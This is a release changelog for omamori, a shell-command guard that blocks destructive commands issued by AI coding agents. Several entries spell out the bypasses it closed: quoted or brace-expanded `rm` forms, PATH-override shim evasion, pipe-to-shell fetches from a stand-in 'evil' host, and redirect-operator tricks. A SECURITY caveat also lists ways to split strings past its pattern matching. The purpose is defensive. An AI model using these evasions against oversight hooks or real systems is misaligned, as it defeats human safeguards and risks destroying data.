**Summary**: Parser hardening — static shell expansion obfuscation detection. New `raw_has_verb_obfuscation()` scanner runs before `shell_words::split()` to catch ANSI-C quoting (`$'rm'`), locale quoting (`$"rm"`), parameter expansion (`${IFS}rm`), and brace expansion (`{rm,-rf,/}`) at verb position that the POSIX tokenizer silently strips ([#176](https://github.com/yottayoshida/omamori/issues/176)). Wrapper-aware: detects obfuscation through `sudo`, `env`, `timeout`, and all other `TRANSPARENT_WRAPPERS`. Mid-word concatenation (`r$'m'`) also caught. Redirect-axis test coverage systematized with a 3D matrix ([#219](https://github.com/yottayoshida/omamori/issues/219)). Property tests pin monotonicity (no FP regression) and completeness (all target patterns detected) ([#146](https://github.com/yottayoshida/omamori/issues/146)).

### Added

- **`raw_has_verb_obfuscation()`** in `src/unwrap.rs` ([#176](https://github.com/yottayoshida/omamori/issues/176)). Single-pass character scanner with quote tracking that runs on the normalized string before `shell_words::split()`. Detects `$'` (ANSI-C), `$"` (locale), `${` (parameter expansion) anywhere in the verb word, and `{` with unquoted `,` at verb-word prefix. Skips env assignments (`KEY=VAL`), redirect operators, and transparent wrapper prefixes (reusing `TRANSPARENT_WRAPPERS` as single source of truth). Returns early to `ParseResult::Block(BlockReason::ObfuscatedExpansion)`.
- **`BlockReason::ObfuscatedExpansion`** variant. Block message: fixed string `"obfuscated command"` (no detection mechanism details, per v0.9.5 invariant). Detection layer: `"layer2:obfuscated-expansion"` for forensic attribution.
- **`#[non_exhaustive]`** on `BlockReason` enum. Enables future variant addition without semver break.
- **Redirect-axis 3D matrix** ([#219](https://github.com/yottayoshida/omamori/issues/219)). 35 new `redirect-3d-*` integration test cases spanning wrapper (9 TRANSPARENT_WRAPPERS + bare) × redirect-operator (`2>&1`, `>`, `>>`, `&>`, `<<<`) × compound-operator (`;`, `&&`, trailing) axes, plus 8 false-positive pins for legitimate redirect patterns.
- **Property tests** ([#146](https://github.com/yottayoshida/omamori/issues/146)). `obfuscated_expansion_monotonicity`: 24-entry known-allow corpus stays Allow. `obfuscated_expansion_completeness`: 7 expansion verb forms × 7 wrapper prefixes all produce `Block(ObfuscatedExpansion)`.
- 18 block + 8 FP pin unit tests for `raw_has_verb_obfuscation` in `src/unwrap.rs`.
- 24 integration tests for ObfuscatedExpansion (4 bare block, 1 mid-word, 2 compound, 1 env-assign, 10 wrapper × obfuscation cross-product, 6 FP).

### Changed

- **README.md** Layer 2 evasion description updated to include static shell expansion obfuscation. Structural limitations section refined: "Obfuscated commands" now distinguishes runtime-evaluated forms (not caught) from static shell expansion at verb position (caught since v0.10.2).
- **SECURITY.md** Defense Boundary Matrix: added "Static shell expansion obfuscation" row (Caught, Layer 2). Structural limits: refined "Obfuscated commands" to distinguish runtime vs static forms. Added "Mid-word brace expansion" as known limitation.

### References

- [#235](https://github.com/yottayoshida/omamori/pull/235) — `test(hook): add redirect-axis 3D matrix coverage (#219)`. Closes [#219](https://github.com/yottayoshida/omamori/issues/219).
- [#236](https://github.com/yottayoshida/omamori/pull/236) — `feat: detect shell expansion obfuscation at verb position (#176)`. Closes [#176](https://github.com/yottayoshida/omamori/issues/176).
- [#237](https://github.com/yottayoshida/omamori/pull/237) — `test: add ObfuscatedExpansion property tests (#146)`. Closes [#146](https://github.com/yottayoshida/omamori/issues/146).

## [0.10.1] - 2026-05-05

**Summary**: PATH bypass closure + defense boundary matrix. Layer 2 hook now detects PATH-override patterns (`PATH=/usr/bin:$PATH rm`, `env PATH=/usr/bin rm`, and GNU env grammar variants) that bypass the Layer 1 shim ([#227](https://github.com/yottayoshida/omamori/issues/227)). README reframed from feature catalog to bounded-guarantee style with verifiable claims table and deterministic-guard positioning. SECURITY.md gains a Defense Boundary Matrix (caught / not caught by design / structural limit) and a known-bypass-becomes-row maintenance rule. New RELEASE.md codifies the three-tier release gate (patch / security / v1.0).

### Added

- **`detect_path_shim_bypass()`** in `src/engine/hook.rs` ([#227](https://github.com/yottayoshida/omamori/issues/227)). Phase 1B detection for two categories: (1) inline `PATH=` assignment followed by a `SHIM_COMMANDS` member, (2) `env` grammar variants (`env`, `env -i`, `env -u`, `env --`, `/usr/bin/env`) with `PATH=` override targeting shimmed commands. Uses `installer::SHIM_COMMANDS` as single source of truth. Returns `BlockMeta("path_shim_bypass")`.
- **Defense Boundary Matrix** in SECURITY.md. Three-category table: Caught (13 surfaces with layer coverage), Not caught by design (2 surfaces), Not caught structural limit (5 surfaces). Each row maps attack surface → layer coverage → verification method.
- **Known-bypass-becomes-row rule** in SECURITY.md. Every new bypass must produce a matrix row, a `hook_integration.rs` corpus entry, and a Known Limitations entry.
- **RELEASE.md**. Three-tier release gate model: patch (CI gates), security-affecting (bypass corpus + matrix + live path), v1.0 (full live-path acceptance).
- 17 unit tests and 8 integration test cases for PATH override detection.

### Changed

- **README.md** reframed as verifiable deterministic guard ([#222](https://github.com/yottayoshida/omamori/issues/222)). "Guarantees" → "Verifiable Claims" with each claim mapped to a verification command. Position statement: "deterministic semantic guard — no model calls, no daemon, no network dependency." Capability paragraphs consolidated into Defense Layers table. Tool Compatibility restructured as per-tool matrix. "Real-world Effect" → "Field Notes."
- **ACCEPTANCE_TEST.md** T-3' updated to reference `detect_path_shim_bypass()` closure.
- **SECURITY.md** Hook Coverage table: PATH override bypass row added. Known Limitations section A: v0.10.1 closure row added. Operator reading-path updated to include Defense Boundary Matrix.

### Fixed

- **PATH override shim bypass** ([#227](https://github.com/yottayoshida/omamori/issues/227)). `PATH=/usr/bin:$PATH rm dummy.txt` previously bypassed Layer 1 shim and was not detected by Layer 2 hook. Now blocked as `BlockMeta("path_shim_bypass")`. Acceptance test T-3' now PASS.

### References

- [#229](https://github.com/yottayoshida/omamori/pull/229) — `fix(hook): detect PATH override that bypasses shim protection`. Closes [#227](https://github.com/yottayoshida/omamori/issues/227).
- [#231](https://github.com/yottayoshida/omamori/pull/231) — `docs(readme): reframe as verifiable deterministic guard (#222 part 1)`.
- [#232](https://github.com/yottayoshida/omamori/pull/232) — `docs(security): add Defense Boundary Matrix (#222 part 2)`.
- [#233](https://github.com/yottayoshida/omamori/pull/233) — `docs: add RELEASE.md + update ACCEPTANCE_TEST.md T-3'`. Closes [#222](https://github.com/yottayoshida/omamori/issues/222).
- [#230](https://github.com/yottayoshida/omamori/pull/230) — `ci(fuzz): pin nightly to 2026-05-03`.

## [0.10.0] - 2026-05-04

**Summary**: Verifiability release — `omamori report` audit aggregation subcommand ([#221](https://github.com/yottayoshida/omamori/issues/221)) and `omamori doctor` trust dashboard restructure ([#220](https://github.com/yottayoshida/omamori/issues/220)). The report subcommand surfaces block counts by layer/provider, unknown-tool fail-open counts, and hash-chain integrity status over a configurable time window (1d–90d). The doctor command is restructured from a flat checklist into a 4-section trust dashboard (Layer 1 → Layer 2 → Integrity → Recent risk signals) with a top-line `Protection status: OK / WARN / FAIL` verdict and a new `--json` summary block for programmatic consumption. Together these close the verifiability gap: users can now answer "is omamori working?" (doctor) and "what has omamori done?" (report) without reading raw audit logs.

### Added

- **`omamori report` subcommand** ([#221](https://github.com/yottayoshida/omamori/issues/221)). Read-only audit log aggregation. `--last <duration>` (1d–90d, default 7d), `--json` (7-field stable schema: `period_days`, `actual_window_days`, `total_blocks`, `by_layer`, `by_provider`, `chain_status`, `unknown_tool_fail_opens`), `--verbose` (adds chain-break sequence detail). No AI environment guard — consistent with `audit show` / `audit unknown` precedent. Per-rule breakdowns deliberately excluded from report output to avoid exposing attack optimization information; use `audit show --rule <name>` for per-rule investigation.
- **`ReportAggregate` aggregation library** in `src/audit/report.rs`. `aggregate_report(&AuditConfig, days) -> ReportAggregate` with `open_read_nofollow` symlink defense (SEC-R10), shared reader discipline with `verify_chain` (SEC-R11), graceful fallback on read/parse failure (zeros + Unavailable). `ChainStatus` enum with `#[serde(skip_serializing)]` on `at_seq` field (SEC-R8). `classify_layer` function buckets `detection_layer` values into `layer1` / `layer2` / `shape-routing` / `unclassified` with strict colon-delimited prefix matching to prevent false classification.
- **`omamori doctor` trust dashboard** ([#220](https://github.com/yottayoshida/omamori/issues/220)). Top-line `Protection status: OK / WARN / FAIL` verdict. 4-section grouping: `[Layer 1]` (Shims + PATH), `[Layer 2]` (Hooks), `[Integrity]` (Config + Core Policy + Baseline), `[Recent risk signals]` (block count, unknown-tool fail-opens, audit chain status from `aggregate_report`). Section-level status indicators (OK/WARN/FAIL per section).
- **`omamori doctor --json` summary block**. `summary` object at top level with `protection_status`, `layer1`, `layer2`, `integrity` fields. Existing `items[]` array preserved for backward compatibility.
- **`DoctorSection` enum** in `src/cli/checks_display.rs`. 4 variants (`Layer1`, `Layer2`, `Integrity`, `RiskSignals`) with `group_by_section()` classifier mapping existing check labels to sections. Shared between human and JSON output paths.
- **ACCEPTANCE_TEST.md D-5/D-6/D-7** (doctor trust dashboard) and **Rep-1 through Rep-8** (report subcommand). Rep-3 verifies SEC-R2 7-field JSON schema with `jq` assertion. Rep-7 verifies SEC-R8 chain_status 3-state. Rep-8 verifies `by_rule` absence.
- **SECURITY.md `### Report Read Access (v0.10.0+)`**. Documents same-user OS threat model extension, 7-field schema boundary, provider aggregation channel separation, accepted risk of AI agent polling.

### Changed

- **`omamori doctor` output restructured** from flat checklist to 4-section trust dashboard. Top-line verdict is now `Protection status: OK / WARN / FAIL` instead of the previous summary line. Section headers `[Layer 1]`, `[Layer 2]`, `[Integrity]`, `[Recent risk signals]` group related checks. **This is a breaking change for scripts parsing doctor output** — use `--json` for stable programmatic access.
- **ACCEPTANCE_TEST.md D-1 assertion updated**: `stdout ~~ /healthy/` → `stdout ~~ /Protection status: OK/` to match the new trust dashboard format.

### Fixed

- **`aggregate_events` action string mismatch** (discovered via Codex R1). The aggregation function checked `event.action == "deny"` but the audit writer uses `"block"` (both Layer 1 `ActionKind::Block.as_str()` and Layer 2 `hook.rs` audit path). Report would have returned 0 blocks on all real audit data. Fixed to `event.action == "block"`.
- **`classify_layer` false prefix matching**. `starts_with("layer2")` would have matched hypothetical values like `"layer20"` or `"layer2evil"`. Fixed to `dl == "layer2" || dl.starts_with("layer2:")` with strict colon delimiter, matching the `detection_layer` taxonomy defined in `hook.rs::VALID_DETECTION_LAYERS_STATIC`.

### For users

- **New command**: `omamori report` — run after `omamori doctor` to see what omamori has been doing. `omamori report` for a quick 7-day summary, `omamori report --last 30d` for a month, `omamori report --json` for machine-readable output.
- **Doctor output changed**: `omamori doctor` now shows a trust dashboard with `Protection status: OK / WARN / FAIL` at the top. If you parse doctor output in scripts, switch to `omamori doctor --json` which provides a stable `summary` object.
- No installation change required. `brew upgrade omamori` followed by any shim invocation auto-syncs as before.
- macOS-only. v0.10.0 introduces no platform expansion.
- Existing `audit.jsonl` continues to verify against the same hash chain; `CHAIN_VERSION` is unchanged.

### PRs

- [#223](https://github.com/yottayoshida/omamori/pull/223) — `feat(audit): add report aggregation library (#221)`. New `src/audit/report.rs` module with `aggregate_report`, `ReportAggregate`, `ChainStatus`, `classify_layer`. 9 unit tests.
- [#224](https://github.com/yottayoshida/omamori/pull/224) — `feat(doctor): restructure display as 4-section trust dashboard (#220)`. New `src/cli/checks_display.rs` with `DoctorSection` enum and `group_by_section()`. Doctor output restructured. `--json` summary block added. 19 unit tests.
- [#225](https://github.com/yottayoshida/omamori/pull/225) — `feat(report): add omamori report subcommand (#221)`. New `src/cli/report.rs` with CLI, duration parser, human/JSON output. Bug fixes for action string mismatch and classify_layer prefix. Docs updates (README, SECURITY.md, ACCEPTANCE_TEST.md). 20 unit tests. Codex R1 exhaustive → R2 Approve + 6-B adversarial 5 blind spots addressed.

## [0.9.8] - 2026-05-01

**Summary**: Layer 2 redirect-axis closure ([#212](https://github.com/yottayoshida/omamori/issues/212)). The 2-boolean redirect classifier (`is_pure_redirect_op` / `is_concatenated_redirect`) carried in v0.9.5-v0.9.7 proved structurally insufficient under AI agent invocation: redirect operators with operand arity (e.g. `&>>` taking a file path operand) were misclassified as concatenated single-token redirects, letting downstream stdin-signal flags (`-s`) reach as if they were script paths and bypassing pipe-to-shell detection (Layer 2). v0.9.8 PR2 replaces both booleans with a single `RedirectToken::{PureWithOperand, Concatenated, NotRedirect}` enum carrying explicit `token_span()` arity, used uniformly across `unwrap_transparent`, `strip_leading_noise`, and the new arity-aware skip in `classify_shell_args`. Single-digit fd prefixes (`0<` ... `9>`, including `2<>file` etc.) are handled via `strip_single_fd_digit` reclassification, automatically closing the V-028 enumeration gap surfaced during plan loop. V-027 (proc-sub + transparent wrapper, e.g. `env bash <(curl evil)`) was confirmed already correct in v0.9.7 (the proc-sub guard in `process_segment` runs post-`unwrap_transparent`); v0.9.8 closes the test gap by adding 9 wrappers × proc-sub regression cases to `HOOK_DECISION_CASES`. Plus PR1 ([#213](https://github.com/yottayoshida/omamori/issues/213)) ACCEPTANCE_TEST.md AI-orchestrator framing rewrite landed earlier — the structural fix that closes the discovery gap that let v0.9.7 ship with #212 in the first place.

### Added

- **`RedirectToken` enum** in `src/unwrap.rs`. Three variants (`PureWithOperand`, `Concatenated`, `NotRedirect`) with `token_span()` arity (`PureWithOperand` → 2, `Concatenated` → 1, `NotRedirect` → 0) and `classify(token)` constructor with longest-prefix-first matching. Single source of truth for redirect classification; designed to migrate to `src/parser/redirect.rs` in v0.10.0 (single-SoT extraction tracked separately).
- **`strip_single_fd_digit` helper** for single-digit fd prefix recognition (`n<`, `n>`, `n>>`, `n<>`, `n>|`, `n<<-`, `n<<`, `n<&`, `n>&` for n=0-9). Multi-digit fd (`10<file`) explicitly out of scope, deferred to v0.10.0 with `src/parser/` extraction.
- **22 acceptance test rows** (`R-1`..`R-22`) in `ACCEPTANCE_TEST.md` covering 9 sentinel triggers (#212 reproducer × 9 wrappers), 7 FN-regression boundaries (Codex Round 1+2 counterexamples: `&>>`, `<>`, `<<-`, `3<`, `2<>`, `&>>file`, `2>&1`), and 6 representative V-027 proc-sub + wrapper rows. Full-coverage stochastic via existing proptest generator.
- **20 new `HOOK_DECISION_CASES`** in `tests/hook_integration.rs`: 11 redirect-axis closure rows (`redirect-axis-*-block`, including 6 wrapper-variant rows added per Codex R1 P1 coverage-gap fix) + 9 V-027 proc-sub + wrapper regression rows (`v027-proc-sub-*-block`).
- **16 new unit tests** in `src/unwrap.rs::tests`: `redirect_token_classify_table` (64-entry exhaustive classification table, including fd-dup separated-operand exact rows added per Codex R1 P0 fix), `redirect_token_token_span_arity`, `redirect_token_is_redirect`, 8 FN-regression boundary tests pinning the Codex Round 1+2 counterexamples as Block (including `pipe_to_env_bash_fd_dup_separated_dash_s_blocks` for the `<&` / `>&` exact form added per R1 P0), 5 FP-pin tests (3 standard + 2 Phase-2-architect-discovered: quoted-literal `'2>&1'` block-still-fires + malformed-redirect `2>&` fail-close, minus the deliberately-omitted `>|` FP-pin — see Removed below).
- **`SECURITY.md ### Forensic semantics`** subsection under Layer 2 Deny Coverage. Documents the contract: an audit row exists for every Claude Code / Codex `hook-check` Layer 2 deny verdict (`BlockMeta` / `BlockRule` / `BlockStructural`); the absence of a row in those provider paths implies `Allow` (or, in the limit, a missed-detection bypass). Provider scope: Cursor hooks emit stderr-only deny messages without an audit-log append, so absence in the audit log does not imply Cursor deny did not happen. HMAC chain integrity is not the same as forensic completeness — the chain protects against tampering with recorded events, not against under-recording.
- **`SECURITY.md A. Closed in v0.9.x series` v0.9.8 row** documenting the redirect-axis closure with the same precedent format used for v0.9.5 wrapper closure and v0.9.6 env-S closure (no GHSA filing per maintained operating-model consistency).
- **Performance benchmarks** in `benches/` using `criterion = "0.8.2"` ([#124](https://github.com/yottayoshida/omamori/issues/124)). Three suites (`hook_check`, `unwrap_parse`, `audit_append`) cover the JSON-parse → command-check pipeline, command tokenization, and audit ledger append (flock + tail-seek chain read + HMAC entry hash + JSON serialize + fs append). Excluded from the crates.io tarball via the `Cargo.toml [package] include` allowlist (Invariant #4); the `crate-contents-guard` CI job is the defense-in-depth layer. Regression budget for v0.9.8 is observe-only — bench numbers surface in the PR description but no CI gate fires on regression. Relative-comparison gating shifts in v0.9.9+ once 3-4 release baselines exist. CI runs `cargo bench --no-run` as a new `bench-compile` job (compile-check only; CI runner variance makes wall-clock measurements unreliable, so measurement stays local).
- **README "Performance" claim**: hook check completes in under 0.1 ms (block ~1 µs, allow ~57 µs measured via the new bench harness; both are dwarfed by per-command subprocess startup cost). Replaces the implicit "no published numbers" stance that prompted [#124](https://github.com/yottayoshida/omamori/issues/124).

### Changed

- **`is_pure_redirect_op` / `is_concatenated_redirect` deleted** in favor of `RedirectToken::classify`. Caller sites (`unwrap_transparent` redirect-skip block, `strip_leading_noise` body, new arity-aware skip in `classify_shell_args`) now route through the enum; idx advance is `idx.saturating_add(kind.token_span()).min(len)` uniformly.
- **`classify_shell_args` arity-aware skip inserted** at the loop head (right after `let t = args[idx]`), before option parsing. Bash treats redirects as shell metadata, not positional args or flags — they don't satisfy the "first script-path positional" branch and don't toggle the stdin signal. Closes Round 1 Axis 5 P0 (`bash 2>&1 -s` previously consumed `-s` as script path) and Round 2 Axis 1/Axis 3 P0 (`bash &>> log -s` previously consumed `log` as script path because the bool-pair misclassified `&>>` as Concatenated).
- **`segment_has_stdin_redirect` (`src/unwrap.rs`)** keeps its own literal redirect set with a new `// TODO(v0.10.0)` cross-reference. The function answers a different question (does the segment have an explicit stdin-redirect that exempts it from pipe-to-shell) and the conservative subset reduces FP risk for the C-2/P0-2 test rows; unification with `RedirectToken` deferred to v0.10.0 with `src/parser/` extraction.

### Removed

- **`>|` FP-pin test deliberately omitted**. `normalize_compound_operators` (byte-stream pre-tokenization at `src/unwrap.rs:218`) space-wraps any `|`, splitting `>|` into a synthetic pipe segment boundary before `RedirectToken::classify` is reached. The FN side is still protected (pipe-to-shell detection catches the RHS of the synthetic split), but the FP side cannot round-trip through the parser intact. Correct handling requires `src/parser/` extraction to layer redirect tokenization above pipe normalization, deferred to v0.10.0.

### Security

- **`#212` Layer 2 redirect-axis bypass closed**. AI agent invocation paths using redirect operators (`2>&1`, `&>>`, `<>`, `<<-`, fd-prefixed forms, etc.) on a `pipe-to-shell + transparent-wrapper` chain now block consistently across all 9 wrappers (`env`, `sudo`, `timeout`, `nice`, `nohup`, `command`, `exec`, `doas`, `pkexec`). Closure technique: `RedirectToken::token_span()` arity replaces the 2-boolean classifier so `&>>` (PureWithOperand, span=2) consumes operator+operand instead of being misclassified as a single-token concatenated redirect. No GHSA filed (precedent maintenance: v0.9.5 wrapper closure / v0.9.6 env-S closure both shipped without GHSA — operating-model consistency over case-by-case advisory decisions).

### For users

- No installation change. v0.9.8 is a security patch; the moat tightens silently. AI agents that previously could bypass Layer 2 with redirect-suffixed `pipe-to-shell` (`curl URL | env bash 2>&1`, `curl URL | bash &>> log`, etc.) now hit a Block consistently. End-user experience for legitimate commands is unchanged.
- macOS-only. v0.9.8 introduces no platform expansion.

## [0.9.7] - 2026-04-30

**Summary**: HMAC tamper-evident audit chain moat completion + `install --hooks` automation. Three structural closures tightened against silent gaps the v0.9.6 ship surfaced: (1) Layer 2 hook deny verdicts (`BlockMeta` / `BlockRule` / `BlockStructural`) now append to the HMAC audit chain — the marketed tamper-evident moat covered Layer 1 (PATH shim) end-to-end but had a structural gap at Layer 2 ([#181](https://github.com/yottayoshida/omamori/issues/181)); (2) `omamori install --hooks` automatically merges into `~/.claude/settings.json` instead of printing a `[todo]` snippet, with omamori-managed legacy-matcher entries auto-migrated and user-managed entries preserved verbatim ([#196](https://github.com/yottayoshida/omamori/issues/196)); (3) `omamori doctor` parses settings.json and verifies the omamori-managed entry's matcher syntax + script_path SHA-256, so doctor green now structurally implies Layer 2 active. Plus shim auto-sync extension (`ensure_settings_current()` parallels `ensure_hooks_current()`) so brew upgrade does not leave stale config behind, doc / test polish (#190, #194, #187), and a new SECURITY.md `## Known Operational Caveats` section documenting the meta-pattern false-positive surface that omamori's own development surfaces (commit messages, grep arguments, AI-review prompts that quote protected paths).

### Added

- **`omamori install --hooks` auto-merges `~/.claude/settings.json`** ([#196](https://github.com/yottayoshida/omamori/issues/196)). The previous `[todo]` snippet output asking the user to manually copy a JSON block is replaced by an in-place merge with `.bak` backup. New `merge_claude_settings()` mirrors the v0.9.5 `merge_codex_hooks` pattern but is a separate helper for Claude Code spec / atomic 0o600 write / 5-variant outcome enum (`Created` / `Merged` / `AlreadyPresent` / `MatcherMigrated` / `Skipped(reason)`).
- **Q2=c partial matcher migration**. omamori-managed Claude Code settings.json entries (identified by `command` field `~/.omamori/` prefix) carrying the legacy boolean matcher (`"tool == \"Bash\""`) are auto-migrated to the current spec simple string `"Bash"`. User-managed entries with legacy matchers receive a warning only — the principle "user config is not auto-edited" is preserved.
- **`ensure_settings_current()` shim auto-sync**. Mirrors `ensure_hooks_current()`: every shim invocation does a fast version check on `~/.claude/settings.json`, and if the omamori-managed entry's matcher / script_path drifted (e.g. after `brew upgrade`), the entry is auto-refreshed. Adds <0.1ms per invocation in the steady state.
- **`omamori doctor` settings.json verification**. New `check_claude_settings_integration` parses `~/.claude/settings.json`, locates the omamori-managed entry by command-path prefix, and verifies matcher syntax (current `"Bash"` form) plus `script_path` SHA-256 matches the installed hook script. Doctor green now structurally implies Layer 2 active.
- **DI-9 behavioral pins** ([#187](https://github.com/yottayoshida/omamori/issues/187) item 2). Two new entries in `tests/hook_integration.rs::HOOK_DECISION_CASES` covering `omamori doctor --fix` and `omamori explain` — the two `blocked_string_patterns()` entries that previously lacked behavioral coverage. PR4's "every blocked_string_patterns() entry should have at least one behavioral fixture" thesis applies universally.
- **Per-category floor map** ([#187](https://github.com/yottayoshida/omamori/issues/187) item 1). New `META_PATTERN_CATEGORY_FLOORS` const (12 prefixes / sum 23) catches category-selective drop that the global ≥18 floor misses. Defense-in-depth alongside the global floor; each prefix anchors with trailing `-` to prevent sub-prefix collision (`bin-rm-` vs `bin-rmdir-`).
- **Three new chain tamper class tests** ([#187](https://github.com/yottayoshida/omamori/issues/187) item 4). `chain_tamper_reorder_detected`, `chain_tamper_middle_deletion_detected`, `chain_tamper_genesis_rewrite_detected` — each pinning the raw on-disk signal (golden hash divergence) AND `verify::verify_chain` detector E2E (`broken_at.is_some()`) against `GOLDEN_ENTRY_HASHES` / `GOLDEN_GENESIS`. Lib tests 655 → 658.
- **`SECURITY.md ## Known Operational Caveats`** (new top-level section). Documents the Layer 2 meta-pattern substring-match false-positives that surface in developer workflows: commit messages, grep arguments, AI-review prompts that quote protected paths. Records four workarounds (`git commit -F`, contiguous-string splitting on the Bash command line, AI-tool file-edit interfaces, Codex MCP channel). Documented so operators reading omamori's own commit history understand that an occasional false-positive block during development is *evidence the layer is working*, not a regression.

### Changed

- **Layer 2 hook deny path appends to the HMAC audit chain** ([#181](https://github.com/yottayoshida/omamori/issues/181) B-1). Pre-v0.9.7, deny verdicts at `claude-pretooluse.sh` (`BlockMeta` / `BlockRule` / `BlockStructural`) wrote to stderr only and were absent from `audit.jsonl`. Every deny verdict now appends an audit event with `action = "block"`, `result = "block"`, before stderr emission. Best-effort with respect to the decision: an append failure surfaces a stderr warning but does not flip the block (fail-close on safety, fail-open on observability — mirrors the v0.9.6 PR6 `unknown_tool_fail_open` pattern).
- **`detection_layer` taxonomy extended for Layer 2** ([#181](https://github.com/yottayoshida/omamori/issues/181) C-1). Layer 2 deny events now carry one of: `"layer2:meta-pattern"` (string-level), `"layer2:rule"` (token-level rule match), `"layer2:pipe-to-shell:{wrapper}"` (transparent-wrapper pipe-to-shell, where `{wrapper}` is the basename from `unwrap::TRANSPARENT_WRAPPERS` — `env`, `sudo`, `timeout`, `nice`, `nohup`, `command`, `exec`, `doas`, `pkexec`), or `"layer2:structural"` (parse error / depth / dynamic generation / bare-shell pipe RHS). CHAIN_VERSION remains `1` — these are new string values for the existing field, following the v0.9.6 PR6 `"shape-routing"` precedent.
- **`audit show` table widened for PR6 / PR2 / PR3 event-class strings** ([#190](https://github.com/yottayoshida/omamori/issues/190) B-2). COMMAND column `{:<8}` → `{:<24}`, ACTION column `{:<15}` → `{:<24}`. PR6 reused these columns to carry tool_name (e.g. `FuturePlanWriter`) and `unknown_tool_fail_open` (22 chars) which overflowed the legacy widths; v0.9.7 deny-path additions similarly carry `block` plus `detection_layer` strings up to ~24 chars. No schema break, no field-semantics change. Regression test `show_pr6_unknown_tool_fail_open_keeps_columns_aligned` pins byte positions.

### Security

- **Block-reason stderr text invariant maintained**. Wrapper kind (in `detection_layer`) flows into the audit log only — stderr text stays the v0.9.5 fixed string (`"pipe to shell interpreter"` for all pipe-to-shell variants regardless of wrapper). The two channels are deliberately separated: an AI agent observing only stderr cannot iterate on wrapper variants while a forensic operator reading the audit log gets full attribution including the specific wrapper basename.
- **`PROTECTED_FILE_PATTERNS` covers `~/.claude/settings.json`** in 4 forms (absolute / `~` / `$HOME` / symlink) plus broken-parent canonicalize fallback. The `is_protected_file_path` guard now blocks AI Edit / Write / MultiEdit operations on the file in all canonical forms — the auto-merge install path writes settings.json via a separate non-AI-tool code path that does not cross `is_protected_file_path`.
- **`merge_claude_settings()` atomic write at explicit 0o600**. Settings.json is written via `tmpfile + rename` with explicit `0o600` mode independent of process umask, so a permissive umask cannot widen settings.json file permissions.
- **`merge_claude_settings()` parse-error fail-close**. If `~/.claude/settings.json` exists but does not parse as JSON (corrupted / partial / non-JSON content), the merge aborts with a clear error rather than overwriting — the user keeps their existing file unmodified.
- **`SECURITY.md ### Audit Log Read Access (v0.9.7+)`** ([#190](https://github.com/yottayoshida/omamori/issues/190) B-3). New subsection under Audit Log → Defense Boundary. `audit.jsonl` is `chmod 644` (user-readable) by design; HMAC integrity protects against forgery and tampering, not against read access. Operators who treat AI tool usage itself as confidential are pointed at dedicated OS users / encrypted volumes keyed outside the home directory.
- **SECURITY.md doctor 30-day clock-skew caveat** ([#190](https://github.com/yottayoshida/omamori/issues/190) B-4). New paragraph in "Scope: unknown / new tools" plus matching doc-comment on `src/cli/doctor.rs::print_unknown_tool_fail_open_summary`. Treat the count as a drift indicator, not a forensic counter — significant NTP rewinds skew the cutoff window.

### For users

- No installation change required. `omamori install --hooks` is now genuinely automatic for Claude Code settings.json — the `[todo]` line in the previous output is gone. `brew upgrade omamori` followed by any shim invocation auto-syncs both hooks and settings.json — no manual steps required.
- macOS-only. v0.9.7 introduces no platform expansion.
- Existing `audit.jsonl` continues to verify against the same hash chain; `CHAIN_VERSION` is unchanged. `omamori audit verify` should pass after upgrading. Layer 2 deny events from v0.9.7 onwards are interleaved with the existing Layer 1 events in the same chain.
- SIEM / downstream tooling: filter on `detection_layer` values starting with `"layer2:"` for full Layer 2 coverage. `detection_layer == "layer1"`-only filters silently exclude the new Layer 2 deny events.

### For contributors (CI)

- **Invariant #10** (`scripts/check-invariants.sh`, [#190](https://github.com/yottayoshida/omamori/issues/190) B-1). Pins existence of three v0.9.6 PR6 routing symbols in `src/engine/hook.rs`: `enum InputShape`, `fn classify_input_shape(`, `fn has_routing_field_with_wrong_type(`. Catches silent rename of the routing identity that would un-do v0.9.6's forward-compat fail-open closure.
- **Invariants #6f / #6g / #6h** ([#187](https://github.com/yottayoshida/omamori/issues/187) item 3 + Codex Round 1 P1). #6f pins `fn corpus_includes_meta_pattern_coverage` existence (the floor function itself is subject to silent drop). #6g pins `meta_pattern_count >= (18..23)` literal range. #6h pins `META_PATTERN_CATEGORY_FLOORS` const + iteration so the per-category guard cannot be silently removed leaving the global floor as the only protection.
- **Dependabot cargo ecosystem disabled** ([#202](https://github.com/yottayoshida/omamori/pull/202)). Cargo dependency updates are now manual via `cargo update`; the github-actions ecosystem (security-relevant) remains on monthly patch-only schedule per the v0.9.4 narrow config audit.

### Docs

- **ACCEPTANCE_TEST.md S-2 / S-6 §前提 / A-1 fixes** ([#194](https://github.com/yottayoshida/omamori/issues/194)). S-2 target changed from `/tmp/nonexistent` (trash-redirect on the `rm-recursive-to-trash` rule, exit 1) to `/etc/fstab` (system-owned, trash move EPERMs, fail-close → true deny). S-6 §前提 expanded with "Claude Code 安全層との precedence" warning + shim PATH-precedence verification (`which rm` should resolve to `~/.omamori/shim/rm`); the existing trailer "Layer 1 (S-*) は AI env 非依存" was corrected since shim's non-protected fast path passes through real `rm` (`src/engine/shim.rs:313`) — `CLAUDECODE=1` is required for every S-*/H-*/T-*/A-* row, not just Layer 2 / Tamper / Doctor / Audit. A-1 changed from `omamori audit` (help-only output) to `omamori audit show --rule rm-recursive-to-trash --last 5` with action-vs-result column semantics noted inline.
- **README**: no v0.9.7-specific narrative restructure (PR3 already updated the install --hooks line "applied automatically. No action needed." to be structurally true via the new merge logic).

### Migration notes

- `audit.jsonl` schema: `detection_layer` may now contain values starting with `"layer2:"` in addition to the existing `"layer1"` and `"shape-routing"`. SIEM pipelines that filter on `detection_layer == "layer1"` will silently exclude the new Layer 2 deny events; pipelines wanting full Layer 2 coverage should match values starting with `"layer2:"`.
- `~/.claude/settings.json`: v0.9.7's `omamori install --hooks` will auto-merge an omamori entry into the file (or refresh an existing legacy-matcher omamori entry). User-authored entries are preserved verbatim; the merge is content-additive only. A `.bak` is written before the merge.
- No config-file changes required. `omamori audit verify` continues to validate both pre-v0.9.7 and post-v0.9.7 entries against the same chain.

### Known limitations (carried into a future release)

- Unknown / forward-compat `tool_input` shape catalogue is intentionally narrow. Several known-good Claude Code tools (`NotebookEdit`, `Task`, `TodoWrite`, `WebSearch`) still land in the `unknown_tool_fail_open` branch. The 30-day count surfaced by `omamori doctor` is an upper bound on adversarial activity, not a lower bound — treat as a drift indicator. SECURITY.md "Scope: unknown / new tools" carries the full trade-off.
